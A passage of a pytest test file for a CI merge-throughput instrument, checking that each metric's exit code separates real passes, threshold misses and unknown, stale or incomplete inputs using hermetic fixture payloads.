"""Tests for tools/merge_throughput.py — the merge-throughput instrument (#5215).

Spec: the #5215 merge-throughput plan §10 Task 1 (owns the
pass/fail contract), §3 (protection invariants I4/I6b), §5 (measurement plan),
§11 (exit-code criteria).

The load-bearing assertion class is the CONTRACT tests: every check exits
0 only on a real numeric threshold-satisfying value, 1 on a threshold miss,
2 on UNKNOWN/absent/empty — never 0. These are the tests that make the
instrument's own exit code a non-vacuous criterion.

Hermetic: no network, no DB, no gh. Every live read is injected as a fixture
via `run_check(..., json=...)`. The one optional external read (the rail's
polarity token set) skips when the agent-infra symlink is unresolvable.
"""
from __future__ import annotations

import json as _json
import os
import re
import subprocess
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))

import merge_throughput as mt  # noqa: E402

from tests._docs_drift_step import (  # noqa: E402
    EXPECTED_DOCS_DRIFT_STEP,
    GATE_ENV_ALLOWANCE,
    gate_env_violations,
    gate_scope_violations,
)
from tests._fork_guard import gates_a_mergeable_pr  # noqa: E402


def run_check(name, json=None, **opts):
    """Thin alias so the plan's verbatim assertions read naturally."""
    return mt.run_check(name, json=json, **opts)


def _iso(days_ago: float = 0.0) -> str:
    return (datetime.now(UTC) - timedelta(days=days_ago)).strftime(
        "%Y-%m-%dT%H:%M:%SZ"
    )


# ---------------------------------------------------------------------------
# Step 1 contract tests — verbatim from the plan (§10 Task 1 Step 1).
# ---------------------------------------------------------------------------

def test_check_threshold_is_not_satisfied_by_unknown():
    assert run_check("drain-rate", json={"merges_per_hour": "UNKNOWN"}, min=12) == 2


def test_check_missing_container_exits_2():
    assert run_check("conflicts", json={}, max=5) == 2


def test_check_missing_capacity_container_exits_2():
    assert run_check("capacity", json={}) == 2


def test_check_real_miss_is_1():
    assert run_check("queue-eta", json={"max_eta_minutes": 852}, max=120) == 1


def test_empty_enumeration_is_unknown_not_zero():
    assert run_check(
        "conflicts", json={"items": [], "total_count": 0, "read_ok": False}, max=5
    ) == 2


def test_conflicts_requires_a_population_floor():
    # A self-consistent 12-item read below a raised floor must fail (not the
    # empty-read path, which the total<1 guard already refuses).
    payload = {"items": [{"number": i, "conflicting": False} for i in range(12)],
               "total_count": 12, "read_ok": True}
    assert run_check("conflicts", json=payload, max=5, min_population=100) == 2


def test_zero_byte_body_is_unknown():
    assert mt.parse_api_body(b"") is mt.UNKNOWN


def test_html_error_body_is_unknown():
    assert mt.parse_api_body(b"<html>502</html>") is mt.UNKNOWN


def test_null_details_url_is_not_green():
    runs = [
        {"app": {"slug": "github-actions"}, "name": "changes", "status": "completed",
         "conclusion": "failure", "id": 2, "details_url": None},
        {"app": {"slug": "github-actions"}, "name": "changes", "status": "completed",
         "conclusion": "success", "id": 3, "details_url": None},
    ]
    assert mt.verdict_from_check_runs(runs) == "UNKNOWN"  # never GREEN


def test_unresolvable_singleton_success_is_not_green():
    runs = [{"name": "changes", "status": "completed", "conclusion": "success"}]
    assert mt.verdict_from_check_runs(runs) == "UNKNOWN"
    assert mt.main_gate(runs) == "UNKNOWN"
    assert mt.mergify_mergeable(runs) == "UNKNOWN"


def test_conjunct_aggregate_any_miss_is_nonzero():
    assert mt.aggregate([1, 0]) == 1 and mt.aggregate([2, 0]) == 2


def test_unknown_conclusion_is_red():
    assert mt.verdict_from_check_runs(
        [{"name": "x", "status": "completed", "conclusion": "weird_new"}]
    ) == "RED"


def test_grouping_must_not_shadow_a_red_behind_a_newer_success_in_another_workflow():
    # DISCRIMINATING fixture: an (app, name) grouping picks the globally-newest
    # attempt (id 3 = success) and returns GREEN; only (app, workflow, name)
    # sees workflow A's red.
    runs = [
        {"app": {"slug": "github-actions"}, "name": "changes", "status": "completed",
         "conclusion": "failure", "id": 2, "details_url": ".../runs/2"},   # workflow A
        {"app": {"slug": "github-actions"}, "name": "changes", "status": "completed",
         "conclusion": "success", "id": 3, "details_url": ".../runs/3"},   # workflow B
    ]
    assert mt.verdict_from_check_runs(runs) == "RED"


def test_cancelled_is_non_red_for_main_gate_but_not_mergeable():
    r = [{"name": "python-ci-gate", "status": "completed", "conclusion": "cancelled"}]
    assert mt.main_gate(r) == "NON_RED" and mt.mergify_mergeable(r) == "BLOCKED"


# ---------------------------------------------------------------------------
# Transport / parsing invariant — every check's read path.
# ---------------------------------------------------------------------------

def test_parse_api_body_parses_json():
    assert mt.parse_api_body(b'{"a": 1}') == {"a": 1}


def test_parse_api_body_non_json_is_unknown():
    assert mt.parse_api_body(b"not json at all") is mt.UNKNOWN


def test_parse_api_body_none_is_unknown():
    assert mt.parse_api_body(None) is mt.UNKNOWN


def test_parse_api_body_json_null_is_unknown():
    # A 200-OK `null` body is not a zero value either.
    assert mt.parse_api_body(b"null") is mt.UNKNOWN


def test_every_check_exits_2_on_missing_input():
    """Sweep: an empty/missing payload is never a pass for ANY check."""
    for name in mt.CHECK_NAMES:
        assert run_check(name, json={}) == 2, name


def test_every_check_rejects_a_non_json_string_payload():
    """A *string* injected where a container is expected must not read as 0."""
    for name in mt.CHECK_NAMES:
        assert run_check(name, json=mt.UNKNOWN) == 2, name


# ---------------------------------------------------------------------------
# Polarity — allow-list, null-safe, grouped by (app, workflow, name).
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("conclusion,expected", [
    ("success", "GREEN"),
    ("neutral", "GREEN"),
    ("skipped", "GREEN"),
    ("cancelled", "NON_RED"),
    ("stale", "NON_RED"),
    ("failure", "RED"),
    ("timed_out", "RED"),
    ("action_required", "RED"),
    ("startup_failure", "RED"),
    (None, "RED"),            # a null conclusion is RED, never non-red
    ("mystery_new", "RED"),   # an unrecognised conclusion is RED
])
def test_allow_list_polarity(conclusion, expected):
    runs = [{"name": "x", "status": "completed", "conclusion": conclusion,
             "details_url": ".../runs/1"}]
    assert mt.main_gate(runs) == expected


@pytest.mark.parametrize("conclusion", ["cancelled", "neutral", "skipped", None, "failure"])
def test_mergify_mergeable_only_success_satisfies(conclusion):
    runs = [{"name": "x", "status": "completed", "conclusion": conclusion,
             "details_url": ".../runs/1"}]
    assert mt.mergify_mergeable(runs) == "BLOCKED"


def test_mergify_mergeable_success_is_mergeable():
    runs = [{"name": "x", "status": "completed", "conclusion": "success",
             "details_url": ".../runs/1"}]
    assert mt.mergify_mergeable(runs) == "MERGEABLE"


def test_in_flight_is_unknown_not_green():
    runs = [{"name": "x", "status": "in_progress", "conclusion": None,
             "details_url": ".../runs/1"}]
    assert mt.main_gate(runs) == "UNKNOWN"
    assert mt.verdict_from_check_runs(runs) == "UNKNOWN"
    assert mt.mergify_mergeable(runs) == "UNKNOWN"


def test_empty_runs_is_unknown_never_green():
    assert mt.main_gate([]) == "UNKNOWN"
    assert mt.verdict_from_check_runs([]) == "UNKNOWN"
    assert mt.mergify_mergeable([]) == "UNKNOWN"


def test_newest_attempt_wins_within_a_workflow_via_resolver():
    """A re-run of the SAME job in the SAME workflow: newest id wins."""
    runs = [
        {"name": "changes", "status": "completed", "conclusion": "failure", "id": 2,
         "details_url": "u2"},
        {"name": "changes", "status": "completed", "conclusion": "success", "id": 3,
         "details_url": "u3"},
    ]
    wf = lambda run: "python-ci"  # noqa: E731
    assert mt.verdict_from_check_runs(runs, workflow_of=wf) == "GREEN"


def test_older_red_in_a_different_workflow_is_not_shadowed():
    runs = [
        {"name": "changes", "status": "completed", "conclusion": "failure", "id": 2,
         "details_url": "u2", "workflow": "ci.yml"},
        {"name": "changes", "status": "completed", "conclusion": "success", "id": 3,
         "details_url": "u3", "workflow": "python-ci.yml"},
    ]
    assert mt.verdict_from_check_runs(runs) == "RED"


def test_same_name_in_two_apps_is_two_groups():
    runs = [
        {"name": "lint", "status": "completed", "conclusion": "failure", "id": 1,
         "details_url": "u", "app": {"slug": "github-actions"}, "workflow": "w"},
        {"name": "lint", "status": "completed", "conclusion": "success", "id": 2,
         "details_url": "u", "app": {"slug": "some-app"}, "workflow": "w"},
    ]
    assert mt.verdict_from_check_runs(runs) == "RED"


def test_aggregate_all_clean_is_zero():
    assert mt.aggregate([0, 0, 0]) == 0


def test_aggregate_empty_is_zero():
    assert mt.aggregate([]) == 0


def test_aggregate_unknown_beats_miss():
    assert mt.aggregate([1, 2]) == 2


# ---------------------------------------------------------------------------
# Three-way (0 / 1 / 2) per check.
# ---------------------------------------------------------------------------

NOW = _iso(0)


def _gcheck(name, conclusion, wf="w", **extra):
    return {"name": name, "status": "completed", "conclusion": conclusion,
            "details_url": f"x/{name}", "app": {"slug": "g"}, "workflow": wf,
            **extra}


def _gate(runs, required=None, **extra):
    """A main-gate payload. `total_count` is REQUIRED: partial pagination is 2."""
    payload = {"check_runs": runs, "total_count": len(runs)}
    if required is not None:
        payload["required"] = required
    payload.update(extra)
    return payload


def test_main_gate_three_way():
    ok = _gate([_gcheck("a", "success"), _gcheck("b", "success")], ["a", "b"])
    assert run_check("main-gate", json=ok, strict=True) == 0
    bad = _gate([_gcheck("a", "success"), _gcheck("b", "failure")], ["a", "b"])
    assert run_check("main-gate", json=bad, strict=True) == 1
    assert run_check("main-gate", json={}) == 2


def test_main_gate_lax_is_diagnostic_and_pins_its_polarity(capsys):
    """Without --strict the lax allow-list applies (diagnostic only)."""
    cancelled = _gate([_gcheck("a", "cancelled")], ["a"])
    assert run_check("main-gate", json=cancelled) == 0
    assert "NON_RED" in capsys.readouterr().out
    red = _gate([_gcheck("a", "failure")], ["a"])
    assert run_check("main-gate", json=red) == 1


@pytest.mark.parametrize("status", sorted(mt.IN_FLIGHT_STATUSES))
def test_every_in_flight_status_is_unknown(status):
    run = _gcheck("a", None, status=status)
    assert mt.main_gate([run]) == "UNKNOWN"
    assert mt.verdict_from_check_runs([run]) == "UNKNOWN"
    assert mt.mergify_mergeable([run]) == "UNKNOWN"


def test_main_gate_s1_no_main_signal_arithmetic():
    # 1 observed success + NO_MAIN_SIGNAL contexts ⇒ 0 (they are reported and
    # excluded, not a completeness failure).
    one = _gate([_gcheck("a", "success")], ["a", "b", "c"])
    assert run_check("main-gate", json=one, strict=True, require_fresh=False) == 0
    # all NO_MAIN_SIGNAL ⇒ 2 (the non-vacuity guard)
    none = _gate([], ["a", "b", "c"])
    assert run_check("main-gate", json=none, strict=True) == 2
    # a required context present with failure ⇒ 1
    fail = _gate([_gcheck("a", "failure")], ["a"])
    assert run_check("main-gate", json=fail, strict=True) == 1


def test_main_gate_strict_rejects_cancelled_with_token_named(capsys):
    payload = _gate([_gcheck("python-ci-gate", "cancelled")], ["python-ci-gate"])
    assert run_check("main-gate", json=payload, strict=True) == 2
    assert "cancelled" in capsys.readouterr().out


@pytest.mark.parametrize("conclusion", ["neutral", "skipped"])
def test_main_gate_strict_rejects_neutral_and_skipped(conclusion):
    payload = _gate([_gcheck("python-ci-gate", conclusion)], ["python-ci-gate"])
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_main_gate_strict_scopes_to_required_contexts():
    # A non-required red must not false-red the required gate.
    payload = _gate(
        [_gcheck("python-ci-gate", "success"),
         _gcheck("some-other-check", "failure")],
        ["python-ci-gate"],
    )
    assert run_check("main-gate", json=payload, strict=True) == 0


def test_drain_rate_three_way():
    assert run_check("drain-rate", json={
        "merges_per_hour": 12.5, "merges": 300, "window_hours": 24}, min=12) == 0
    assert run_check("drain-rate", json={
        "merges_per_hour": 2.0, "merges": 48, "window_hours": 24}, min=12) == 1
    assert run_check("drain-rate", json={
        "merges_per_hour": 0.125, "merges": 3, "window_hours": 24}, min=12) == 2
    assert run_check("drain-rate", json={
        "merges_per_hour": 50.0, "merges": 300, "window_hours": 6}, min=12) == 2


def test_drain_rate_self_set_rate_must_reconcile():
    # 15/hr with 300 merges over 24h is not a 15/hr window.
    assert run_check("drain-rate", json={
        "merges_per_hour": 15.0, "merges": 300, "window_hours": 24}, min=12) == 2


def test_drain_rate_stale_record_is_2():
    payload = {"merges_per_hour": 12.5, "merges": 300, "window_hours": 24,
               "verified_at": _iso(30)}
    assert run_check("drain-rate", json=payload, min=12, require_fresh=True) == 2


def test_prs_per_day_three_way():
    assert run_check("prs-per-day", json={"prs_per_day": 250}, min=200) == 0
    assert run_check("prs-per-day", json={"prs_per_day": 100}, min=200) == 1
    assert run_check("prs-per-day", json={"prs_per_day": "UNKNOWN"}) == 2


def test_queue_entry_three_way():
    ok = {"pr": 5, "entered_queue": True, "trigger": "auto_merge_conditions",
          "head_sha": "abc", "run_sha": "abc", "verified_at": NOW}
    assert run_check("queue-entry", json=ok, pr=5, require_fresh=True) == 0
    human = dict(ok, trigger="human_comment")
    assert run_check("queue-entry", json=human, pr=5, require_fresh=True) == 1
    assert run_check("queue-entry", json={}) == 2


def test_queue_entry_stale_head_is_2():
    moved = {"pr": 5, "entered_queue": True, "trigger": "auto_merge_conditions",
             "head_sha": "new", "run_sha": "old", "verified_at": NOW}
    assert run_check("queue-entry", json=moved, pr=5, require_fresh=True) == 2


def test_queue_entry_pr_scoping():
    # Evidence for PR 9 must not satisfy a criterion scoped to PR 5.
    evidence = {"pr": 9, "entered_queue": True, "trigger": "auto_merge_conditions",
                "head_sha": "abc", "run_sha": "abc", "verified_at": NOW}
    assert run_check("queue-entry", json=evidence, pr=5, require_fresh=True) == 2


def test_queue_entry_out_of_window_is_2():
    old = {"pr": 5, "entered_queue": True, "trigger": "auto_merge_conditions",
           "head_sha": "abc", "run_sha": "abc", "verified_at": _iso(30)}
    assert run_check("queue-entry", json=old, pr=5, require_fresh=True) == 2


def test_queue_eta_three_way():
    assert run_check("queue-eta", json={"max_eta_minutes": 60}, max=120) == 0
    assert run_check("queue-eta", json={"max_eta_minutes": 852}, max=120) == 1
    assert run_check("queue-eta", json={"max_eta_minutes": "UNKNOWN"}, max=120) == 2


def test_queue_eta_empty_population_is_2():
    assert run_check("queue-eta", json={"items": [], "total_count": 0, "read_ok": True},
                     max=120, min_depth=1) == 2


def test_queue_eta_partial_read_is_2():
    assert run_check("queue-eta", json={
        "items": [{"eta_minutes": 10}], "total_count": 3, "read_ok": True,
        "max_eta_minutes": 10}, max=120, require_complete=True) == 2


def test_batch_size_three_way():
    ok = {"max_batch_size": 3, "events": 2, "batch_sizes": [2, 3],
          "verified_at": NOW}
    assert run_check("batch-size", json=ok, min=2, min_depth=1, require_fresh=True) == 0
    one = {"max_batch_size": 1, "events": 1, "batch_sizes": [1],
           "verified_at": NOW}
    assert run_check("batch-size", json=one, min=2, min_depth=1, require_fresh=True) == 1
    short = {"max_batch_size": 1, "events": 0, "batch_sizes": [],
             "verified_at": NOW}
    assert run_check("batch-size", json=short, min=2, min_depth=1, require_fresh=True) == 2


def test_cycle_three_way():
    q = [{"duration_minutes": 25, "heavy_leg_conclusion": "success"} for _ in range(5)]
    assert run_check("cycle", json={"runs": q, "median_minutes": 25, "qualifying": 5},
                     max=30, min_depth=5) == 0
    slow = [{"duration_minutes": 37, "heavy_leg_conclusion": "success"} for _ in range(5)]
    assert run_check("cycle", json={"runs": slow, "median_minutes": 37, "qualifying": 5},
                     max=30, min_depth=5) == 1
    short = ([{"duration_minutes": 25, "heavy_leg_conclusion": "success"}] * 2
             + [{"duration_minutes": 25, "heavy_leg_conclusion": "skipped"}] * 3)
    assert run_check("cycle", json={"runs": short, "median_minutes": 25,
                                     "qualifying": 2},
                     max=30, min_depth=5) == 2


def test_cycle_excludes_selector_skipped_runs():
    """A docs-only run concludes success but its heavy jobs are skipped."""
    runs = [{"duration_minutes": 3, "heavy_leg_conclusion": "skipped"} for _ in range(5)]
    assert run_check("cycle", json={"runs": runs, "median_minutes": 3, "qualifying": 0},
                     max=30, min_depth=5) == 2


def test_shard_balance_three_way():
    ok = {"shard_imbalance_minutes": 2.0,
          "legs": {"a": {"conclusion": "success"}, "b": {"conclusion": "success"}}}
    assert run_check("shard-balance", json=ok, max=3) == 0
    bad = dict(ok, shard_imbalance_minutes=10.0)
    assert run_check("shard-balance", json=bad, max=3) == 1
    assert run_check("shard-balance", json={}) == 2
    skipped = {"shard_imbalance_minutes": 1.0,
               "legs": {"a": {"conclusion": "skipped"}, "b": {"conclusion": "success"}}}
    assert run_check("shard-balance", json=skipped, max=3) == 2
    missing = {"shard_imbalance_minutes": 1.0, "legs": {"a": {"conclusion": "success"}}}
    assert run_check("shard-balance", json=missing, max=3) == 2


def test_fast_files_unclassified_three_way():
    assert run_check("fast-files-unclassified",
                     json={"fast_files_unclassified": []}, max=0) == 0
    assert run_check("fast-files-unclassified",
                     json={"fast_files_unclassified": ["test_x.py"]}, max=0) == 1
    assert run_check("fast-files-unclassified", json={}) == 2


def test_attribution_three_way():
    ok = {"pr": 5, "main_red": True, "verified_at": NOW,
          "red_first_observed": "2026-09-26T10:00:00Z",
          "attribution_recorded": "2026-09-26T10:03:00Z"}
    assert run_check("attribution", json=ok, pr=5, max=5, require_fresh=True) == 0
    late = dict(ok, attribution_recorded="2026-09-26T10:30:00Z")
    assert run_check("attribution", json=late, pr=5, max=5, require_fresh=True) == 1
    # a PR with no main red is not-applicable ⇒ 2, never a vacuous pass
    assert run_check("attribution", json={"pr": 5, "main_red": False},
                     pr=5, max=5) == 2


def test_attribution_pr_scoping():
    ok = {"pr": 9, "main_red": True, "verified_at": NOW,
          "red_first_observed": "2026-09-26T10:00:00Z",
          "attribution_recorded": "2026-09-26T10:03:00Z"}
    assert run_check("attribution", json=ok, pr=5, max=5, require_fresh=True) == 2


def test_capacity_three_way():
    ok = {"queued": 10, "in_progress": 3, "oldest_minutes": 60,
          "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
          "verified_at": NOW, "items": [{"id": 1}], "total_count": 1,
          "records": {f: {"verified_at": NOW}
                      for f in mt._CAPACITY_FRESH_FIELDS}}
    assert run_check("capacity", json=ok, max_oldest_minutes=120, min_headroom=1,
                     require_complete=True, require_fresh=True) == 0
    slow = dict(ok, oldest_minutes=200)
    assert run_check("capacity", json=slow, max_oldest_minutes=120, min_headroom=1,
                     require_complete=True, require_fresh=True) == 1
    at_capacity = dict(ok, capacity_at_first_failure=5)
    assert run_check("capacity", json=at_capacity, max_oldest_minutes=120,
                     min_headroom=1, require_complete=True, require_fresh=True) == 1
    assert run_check("capacity", json={}) == 2
    incomplete = dict(ok)
    incomplete.pop("items")
    assert run_check("capacity", json=incomplete, min_headroom=1,
                     require_complete=True) == 2


def test_capacity_require_fresh_needs_per_field_records():
    base = {"queued": 1, "in_progress": 1, "oldest_minutes": 5,
            "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
            "verified_at": NOW}
    # One fresh envelope record cannot vouch for the three measurements.
    assert run_check("capacity", json=base, min_headroom=1, require_fresh=True) == 2
    stale = dict(base, records={f: {"verified_at": NOW}
                                for f in mt._CAPACITY_FRESH_FIELDS})
    stale["records"]["capacity_at_first_failure"] = {"verified_at": _iso(30)}
    assert run_check("capacity", json=stale, min_headroom=1, require_fresh=True) == 2


def test_capacity_headroom_unknown_is_2():
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 5,
               "capacity_at_first_failure": "UNKNOWN",
               "configured_max_parallel_checks": 5, "verified_at": NOW}
    assert run_check("capacity", json=payload, min_headroom=1, require_fresh=True) == 2


def test_capacity_unknown_placeholders_are_2():
    payload = {"queued": "UNKNOWN", "in_progress": "UNKNOWN", "oldest_minutes": 0,
               "capacity_at_first_failure": "UNKNOWN",
               "configured_max_parallel_checks": "UNKNOWN"}
    assert run_check("capacity", json=payload, max_oldest_minutes=120) == 2


def test_capacity_stale_record_with_require_fresh_is_2():
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 5,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
               "verified_at": _iso(30),
               "records": {f: {"verified_at": _iso(30)}
                           for f in mt._CAPACITY_FRESH_FIELDS}}
    assert run_check("capacity", json=payload, min_headroom=1, require_fresh=True) == 2


def _cap_records(**overrides):
    records = {f: {"verified_at": NOW} for f in mt._CAPACITY_FRESH_FIELDS}
    records.update(overrides)
    return records


def test_parallelism_headroom_three_way():
    ok = {"capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
          "records": _cap_records()}
    assert run_check("parallelism-headroom", json=ok, require_fresh=True) == 0
    at_limit = dict(ok, configured_max_parallel_checks=8)
    assert run_check("parallelism-headroom", json=at_limit, require_fresh=True) == 1
    unknown = dict(ok, capacity_at_first_failure="UNKNOWN")
    assert run_check("parallelism-headroom", json=unknown, require_fresh=True) == 2
    # S11 and S14 must agree: a stale capacity_at_first_failure record is 2.
    stale = dict(ok, records=_cap_records(
        capacity_at_first_failure={"verified_at": _iso(30)}))
    assert run_check("parallelism-headroom", json=stale, require_fresh=True) == 2


@pytest.fixture
def gap_repo(tmp_path, monkeypatch):
    """Write the M3 record on disk and point REPO at the temp root."""
    docs = tmp_path / "docs" / "ci"
    docs.mkdir(parents=True)
    (docs / "measurements.json").write_text(
        _json.dumps({"verified_at": NOW, "value": 3}))
    monkeypatch.setattr(mt, "REPO", tmp_path)
    return tmp_path


def _gap_payload(value=2.0, record_verified_at=NOW):
    terms = {
        "ceiling": {"value": 100, "source": "S4"},
        "observed": {"value": round(100 / value, 6), "source": "M1"},
        "effective_parallel": {"value": 3, "source": "M3",
                               "record": "docs/ci/measurements.json",
                               "verified_at": record_verified_at},
        "effective_batch": {"value": 2, "source": "M5"},
        "cycle_minutes": {"value": 37, "source": "M2"},
        "wait": {"value": 1, "source": "M6"},
    }
    return {"gap": {"value": value, "terms": terms}}


def test_gap_three_way(gap_repo):
    assert run_check("gap", json=_gap_payload(1.5), max=2, require_fresh=True) == 0
    assert run_check("gap", json=_gap_payload(3.0), max=2, require_fresh=True) == 1
    assert run_check("gap", json={"gap": {"value": "UNKNOWN"}}) == 2


def test_gap_value_must_reconcile_with_ceiling_over_observed(gap_repo):
    p = _gap_payload(2.0)
    p["gap"]["value"] = 1.0  # ceiling/observed is 2.0
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_gap_requires_m3_provenance(gap_repo):
    p = _gap_payload()
    p["gap"]["terms"]["effective_parallel"]["source"] = "config-default"
    assert run_check("gap", json=p, max=2) == 2


def test_gap_source_without_record_is_2(gap_repo):
    p = _gap_payload()
    del p["gap"]["terms"]["effective_parallel"]["record"]
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_gap_stale_parallel_verified_at_is_2(gap_repo):
    p = _gap_payload(record_verified_at=_iso(30))
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_gap_stale_disk_record_is_2(tmp_path, monkeypatch):
    docs = tmp_path / "docs" / "ci"
    docs.mkdir(parents=True)
    (docs / "measurements.json").write_text(
        _json.dumps({"verified_at": _iso(30), "value": 3}))
    monkeypatch.setattr(mt, "REPO", tmp_path)
    assert run_check("gap", json=_gap_payload(), max=2, require_fresh=True) == 2


def test_gap_missing_record_on_disk_is_2(tmp_path, monkeypatch):
    monkeypatch.setattr(mt, "REPO", tmp_path)
    assert run_check("gap", json=_gap_payload(), max=2, require_fresh=True) == 2


def test_gap_inline_records_cannot_substitute_for_the_file(tmp_path, monkeypatch):
    """S13: an inline copy is not the persisted record on disk."""
    monkeypatch.setattr(mt, "REPO", tmp_path)
    p = _gap_payload()
    p["records"] = {"docs/ci/measurements.json": {"verified_at": NOW}}
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def _languish_payload(languishing=0):
    items = [{"number": i, "state": "open", "moved_in_window": True,
              "classification": "open"} for i in range(12)]
    for i in range(languishing):
        items[i]["moved_in_window"] = False
    return {"items": items, "total_count": 12, "read_ok": True,
            "window_days": 7}


def test_no_languish_three_way():
    excludes = ["hard_stop", "terminal_decision", "draft", "superseded_by"]
    assert run_check("no-languish", json=_languish_payload(0), exclude=excludes,
                     require_complete=True, require_fresh=False) == 0
    assert run_check("no-languish", json=_languish_payload(1), exclude=excludes,
                     require_complete=True, require_fresh=False) == 1
    assert run_check("no-languish", json={}) == 2


def test_no_languish_all_excluded_is_2():
    items = [{"number": i, "classification": "draft", "moved_in_window": False}
             for i in range(12)]
    payload = {"items": items, "total_count": 12, "read_ok": True}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft", "superseded_by"],
                     require_complete=True) == 2


def test_no_languish_structural_population_floor():
    payload = {"items": [{"number": 1, "classification": "open", "moved_in_window": False}],
               "total_count": 1, "read_ok": True}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft", "superseded_by"],
                     require_complete=True) == 2


def test_no_languish_stale_snapshot_is_2():
    payload = _languish_payload(0)
    payload["verified_at"] = _iso(30)
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft", "superseded_by"],
                     require_complete=True, require_fresh=True) == 2


def test_no_languish_task5_schema_is_excluded():
    items = [{"number": i, "bucket": "draft", "draft": True,
              "superseded_by": None, "moved_in_window": False} for i in range(12)]
    payload = {"items": items, "total_count": 12, "read_ok": True}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft", "superseded_by"],
                     require_complete=True) == 2


def test_exclude_unknown_key_is_2():
    assert run_check("no-languish", json=_languish_payload(0), exclude=["not_a_key"],
                     require_complete=True) == 2


def test_baseline_fresh_three_way():
    assert run_check("baseline-fresh", json={"verified_at": NOW}, max_age_days=7) == 0
    assert run_check("baseline-fresh", json={"verified_at": _iso(30)},
                     max_age_days=7) == 1
    assert run_check("baseline-fresh", json={}) == 2


def test_future_verified_at_is_not_fresh():
    assert run_check("baseline-fresh", json={"verified_at": "2099-01-01T00:00:00Z"},
                     max_age_days=7) == 2


def test_queue_entry_non_boolean_is_2():
    payload = {"pr": 5, "entered_queue": "false",
               "trigger": "auto_merge_conditions"}
    assert run_check("queue-entry", json=payload, pr=5) == 2


def test_boolean_is_not_a_number():
    assert mt._as_number(True) is None
    assert run_check("queue-eta", json={"max_eta_minutes": True}, max=120) == 2


def test_queue_eta_self_set_max_must_reconcile():
    payload = {"items": [{"eta_minutes": 10}], "total_count": 1,
               "read_ok": True, "max_eta_minutes": 9999}
    assert run_check("queue-eta", json=payload, max=120, min_depth=1) == 2


def test_batch_size_self_set_max_must_reconcile():
    payload = {"events": 5, "batch_sizes": [1], "max_batch_size": 3,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=1,
                     require_fresh=True) == 2


def test_cycle_self_set_median_must_reconcile():
    runs = [{"duration_minutes": 37, "heavy_leg_conclusion": "success"}
            for _ in range(5)]
    assert run_check("cycle", json={"runs": runs, "median_minutes": 20},
                     max=30, min_depth=5) == 2


def test_parallelism_headroom_require_complete_reconciles():
    ok = {"capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
          "items": [{"id": 1}], "total_count": 1}
    assert run_check("parallelism-headroom", json=ok, require_complete=True) == 0
    partia = dict(ok, total_count=3)
    assert run_check("parallelism-headroom", json=partia, require_complete=True) == 2


def test_assert_queue_head_checks_three_way():
    ok = {"queue_head": "sha1", "names": ["python-ci-gate"],
          "required": ["python-ci-gate"]}
    assert run_check("assert-queue-head-checks", json=ok) == 0
    missing = {"queue_head": "sha1", "names": [], "required": ["python-ci-gate"]}
    assert run_check("assert-queue-head-checks", json=missing) == 1
    assert run_check("assert-queue-head-checks", json={"queue_head": None}) == 2


def test_assert_queue_head_empty_required_is_2():
    assert run_check("assert-queue-head-checks",
                     json={"queue_head": "sha1", "required": [], "names": []}) == 2


def test_strict_unresolvable_singleton_success_is_2():
    payload = _gate([{"name": "a", "status": "completed",
                      "conclusion": "success", "app": {"slug": "g"},
                      "details_url": None}], ["a"])
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_strict_empty_required_is_2():
    payload = _gate([_gcheck("some-other", "success")], [])
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_main_gate_require_fresh_head_binding():
    run = _gcheck("a", "success")
    matched = _gate([run], ["a"], sha="abc", live_main_sha="abc")
    assert run_check("main-gate", json=matched, strict=True, require_fresh=True) == 0
    moved = dict(matched, live_main_sha="def")
    assert run_check("main-gate", json=moved, strict=True, require_fresh=True) == 2
    missing = _gate([run], ["a"])
    assert run_check("main-gate", json=missing, strict=True, require_fresh=True) == 2


def test_unorderable_group_is_unknown_not_green():
    """Two attempts with no usable ids must not be ordered by list position."""
    runs = [
        {"app": {"slug": "g"}, "name": "a", "status": "completed",
         "conclusion": "success", "workflow": "w"},
        {"app": {"slug": "g"}, "name": "a", "status": "completed",
         "conclusion": "failure", "workflow": "w"},
    ]
    assert mt.main_gate(runs) == "UNKNOWN"
    assert mt.verdict_from_check_runs(runs) == "UNKNOWN"
    assert run_check("main-gate", json=_gate(runs, ["a"]), strict=True) == 2


def test_one_orderable_id_does_not_order_an_idless_sibling():
    runs = [
        {"app": {"slug": "g"}, "name": "a", "status": "completed",
         "conclusion": "failure", "workflow": "w"},
        {"app": {"slug": "g"}, "name": "a", "id": 5, "status": "completed",
         "conclusion": "success", "workflow": "w"},
    ]
    assert mt.mergify_mergeable(runs) == "UNKNOWN"


def test_newest_by_id_supersedes_older_red_when_ids_are_present():
    runs = [
        {"app": {"slug": "g"}, "name": "a", "id": 2, "status": "completed",
         "conclusion": "failure", "workflow": "w"},
        {"app": {"slug": "g"}, "name": "a", "id": 3, "status": "completed",
         "conclusion": "success", "workflow": "w"},
    ]
    assert mt.mergify_mergeable(runs) == "MERGEABLE"


def test_strict_reports_no_main_signal_contexts(capsys):
    payload = _gate([_gcheck("a", "success")], ["a", "b"])
    assert run_check("main-gate", json=payload, strict=True) == 0
    out = capsys.readouterr().out
    assert "NO_MAIN_SIGNAL" in out and "b" in out


def test_strict_all_contexts_absent_is_2():
    payload = _gate([_gcheck("other", "success")], ["a", "b"])
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_main_gate_partial_pagination_is_2():
